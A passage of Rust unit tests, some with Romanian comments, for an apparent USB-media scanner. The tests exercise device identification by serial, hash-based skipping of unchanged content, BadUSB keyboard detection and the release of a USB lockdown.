            &Identity::New,
            &files,
            &memory(None, false),
            Hex32([1; 32]),
            1,
        );
        assert_eq!(failed(&cs), vec!["usb.known"]);
        assert_eq!(cs[0].severity, FileVerdict::Clean);
        assert_eq!(verdict_of(&cs), FileVerdict::Clean);
    }

    #[test]
    fn known_device_fast_path_and_changed_content() {
        let s = scanner();
        let id = Identity::Known(trusted("S1"));
        // Acelasi continut ca la ultima analiza `clean`: fara structura si fara fisiere.
        let fast = device_checks(
            &desc(&["08/06/50"]),
            &id,
            &[],
            &memory(Some(Hex32([1; 32])), true),
            Hex32([1; 32]),
            2,
        );
        assert!(failed(&fast).is_empty(), "{:?}", failed(&fast));
        assert!(
            fast.iter()
                .all(|c| !["usb.autorun", "usb.launchers", "usb.hidden_executables"].contains(&c.id.as_str()))
        );
        let content = fast.iter().find(|c| c.id == "usb.content").unwrap();
        assert!(content.detail.as_deref().unwrap().contains("not analysed again"));
        // Continut schimbat: analiza completa, iar detaliul spune de ce.
        let files = vec![file("docs/notes.txt", b"quarterly notes", &s)];
        let changed = device_checks(
            &desc(&["08/06/50"]),
            &id,
            &files,
            &memory(Some(Hex32([2; 32])), false),
            Hex32([1; 32]),
            1,
        );
        let content = changed.iter().find(|c| c.id == "usb.content").unwrap();
        assert!(
            content.passed
                && content
                    .detail
                    .as_deref()
                    .unwrap()
                    .starts_with("changed since the copy verified")
        );
        assert!(changed.iter().any(|c| c.id == "usb.autorun"));
        // Un dispozitiv cunoscut nu este scutit: o tastatura declarata ramane BadUSB.
        let bad = device_checks(
            &desc(&["08/06/50", "03/01/01"]),
            &id,
            &[],
            &memory(Some(Hex32([1; 32])), true),
            Hex32([1; 32]),
            0,
        );
        assert_eq!(verdict_of(&bad), FileVerdict::Malicious);
    }

    #[test]
    fn identity_needs_the_serial_not_only_the_model() {
        let allow = vec![UsbId {
            vendor_id: "1209".into(),
            product_id: "0001".into(),
        }];
        let known = vec![trusted("S1")];
        assert!(matches!(
            identify(&desc(&["08/06/50"]), &known, &allow),
            Identity::Known(_)
        ));
        let mut clone = desc(&["08/06/50"]);
        clone.serial = Some("Z9".into());
        assert!(matches!(identify(&clone, &known, &allow), Identity::AllowlistedModel));
        clone.product_id = "0002".into();
        assert!(matches!(identify(&clone, &known, &allow), Identity::New));
    }

    #[test]
    fn content_is_hashed_always_and_analysed_only_when_it_changed() {
        let dir = std::env::temp_dir().join(format!("media-{}", Uuid::new_v4().simple()));
        std::fs::create_dir_all(dir.join("docs")).unwrap();
        std::fs::write(dir.join("docs/a.txt"), b"alpha").unwrap();
        std::fs::write(dir.join("b.csv"), b"x,y\n1,2\n").unwrap();
        let s = scanner();
        let (content, files, fast) = read_and_analyse(&s, &dir, None).unwrap();
        assert!(!fast && files.len() == 2 && content.len() == 2);
        let root = Hex32(content.root());
        let (again, files, fast) = read_and_analyse(&s, &dir, Some(root)).unwrap();
        assert!(fast && files.is_empty() && Hex32(again.root()) == root);
        // Un fisier adaugat schimba radacina: analiza completa.
        std::fs::write(dir.join("docs/c.txt"), b"gamma").unwrap();
        let (changed, files, fast) = read_and_analyse(&s, &dir, Some(root)).unwrap();
        assert!(!fast && files.len() == 3 && Hex32(changed.root()) != root);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn only_the_matching_unlock_lifts_the_lockdown() {
        let lock = UsbLockdown {
            since: Utc::now(),
            event_id: Uuid::new_v4(),
            device: "Infected stick".into(),
            reason: "content".into(),
        };
        let (o, lift, _) = unlock_decision(Some(&lock), lock.event_id);
        assert!(o == CommandOutcome::Ok && lift);
        let (o, lift, _) = unlock_decision(Some(&lock), Uuid::new_v4());
        assert!(o == CommandOutcome::Rejected && !lift);
        let (o, lift, _) = unlock_decision(None, lock.event_id);
        assert!(o == CommandOutcome::Ok && !lift);
    }

    #[test]
    fn same_device_with_other_content_is_another_leaf() {
        let a = leaf(&desc(&["08/06/50"]), "x", &Manifest::default());
        let b = leaf(
            &desc(&["08/06/50"]),
            "x",
            &Manifest::new(vec![ManifestEntry {
                path: "a".into(),
                size: 1,
                file_hash: Hex32([3; 32]),
            }])
            .unwrap(),
        );
        assert_eq!(a.path, b.path);
        assert_ne!(a.file_hash, b.file_hash);
    }
}
